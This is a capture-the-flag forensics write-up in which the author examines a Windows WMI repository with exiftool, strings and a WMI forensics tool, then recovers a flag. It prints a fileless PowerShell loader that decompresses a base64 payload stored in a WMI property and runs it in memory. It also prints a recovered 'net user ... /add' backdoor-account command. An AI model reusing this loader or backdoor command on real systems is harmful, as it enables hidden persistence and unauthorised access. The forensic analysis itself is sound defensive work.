# After Hours
![1](1.png)

## challange
![2](2.png)
![3](3.png)

## solution
This is a forensic challange. So first download file and check it.
And got 5 files.
![4](4.png)

### Exiftool
```sh
$exiftool *
======== INDEX.BTR
ExifTool Version Number         : 13.25
File Name                       : INDEX.BTR
Directory                       : .
File Size                       : 5.1 MB
File Modification Date/Time     : 2026:07:13 08:57:45+05:30
File Access Date/Time           : 2026:08:10 10:54:40+05:30
File Inode Change Date/Time     : 2026:08:10 10:53:59+05:30
File Permissions                : -rw-rw-r--
Error                           : Unknown file type
======== MAPPING1.MAP
ExifTool Version Number         : 13.25
File Name                       : MAPPING1.MAP
Directory                       : .
File Size                       : 80 kB
File Modification Date/Time     : 2026:07:13 08:46:04+05:30
File Access Date/Time           : 2026:08:10 10:54:40+05:30
File Inode Change Date/Time     : 2026:08:10 10:53:59+05:30
File Permissions                : -rw-rw-r--
Error                           : Unknown file type
======== MAPPING2.MAP
ExifTool Version Number         : 13.25
File Name                       : MAPPING2.MAP
Directory                       : .
File Size                       : 80 kB
File Modification Date/Time     : 2026:07:13 08:54:17+05:30
File Access Date/Time           : 2026:08:10 10:54:40+05:30
File Inode Change Date/Time     : 2026:08:10 10:53:59+05:30
File Permissions                : -rw-rw-r--
Error                           : Unknown file type
======== MAPPING3.MAP
ExifTool Version Number         : 13.25
File Name                       : MAPPING3.MAP
Directory                       : .
File Size                       : 80 kB
File Modification Date/Time     : 2026:07:13 09:00:55+05:30
File Access Date/Time           : 2026:08:10 10:54:40+05:30
File Inode Change Date/Time     : 2026:08:10 10:53:59+05:30
File Permissions                : -rw-rw-r--
Error                           : Unknown file type
======== OBJECTS.DATA
ExifTool Version Number         : 13.25
File Name                       : OBJECTS.DATA
Directory                       : .
File Size                       : 24 MB
File Modification Date/Time     : 2026:07:13 08:57:45+05:30
File Access Date/Time           : 2026:08:10 10:54:40+05:30
File Inode Change Date/Time     : 2026:08:10 10:53:59+05:30
File Permissions                : -rw-rw-r--
Error                           : Unknown file type
    5 image files read
```

Next,
### strings
```sh
 $strings * | grep THM
TRACE_CLASS_ALGORITHM Flag
TRACE_CLASS_ALGORITHM
TRACE_CLASS_ALGORITHM
ISCSI_ERR_INVALID_AUTHMETHOD
ISCSI_ERR_INVALID_CHAP_ALGORITHM
```

Then,
### binwalk
nothing much.

Then start checking files and found out this is windows wmi (Windows WMI (Windows Management Instrumentation) repository data.
Then start checking manually for data.
And first found this:
![5](5.png)

Then use this tool: https://github.com/mayomacam/WMI_Forensics
I updated this tool from python2 to python3.

The only thing which is out place is that script which we got.
I checked all other things i can extract but nothing.
```sh
$file = ([WmiClass]'ROOT\cimv2:Win32_HardwareTelemetry').Properties['ConfigData'].Value;
$o = New-Object IO.MemoryStream;
$d = New-Object IO.Compression.DeflateStream([IO.MemoryStream][Convert]::FromBase64String($file),[IO.Compression.CompressionMode]::Decompress);
$b = New-Object Byte[](1024);
$r = $d.Read($b,0,1024);
while($r -gt 0){
    $o.Write($b,0,$r);
    $r = $d.Read($b,0,1024);
}
[Reflection.Assembly]::Load($o.ToArray()).EntryPoint.Invoke($null,@(,[string[]]@()))|Out-Null
```

and search data this script can access from memory. and found this,
![7](7.png)

```sh
/c net user patch VEhNe1A0dGNoX29wM25lZF90aDNfQmFjS2QwMHJ9 /addOExecution halted: Environment mismatch.
```

and base64 decode it. and got our flag, write different script to search data, those script is in my repo : [WMI_Forensics](https://github.com/mayomacam/WMI_Forensics)
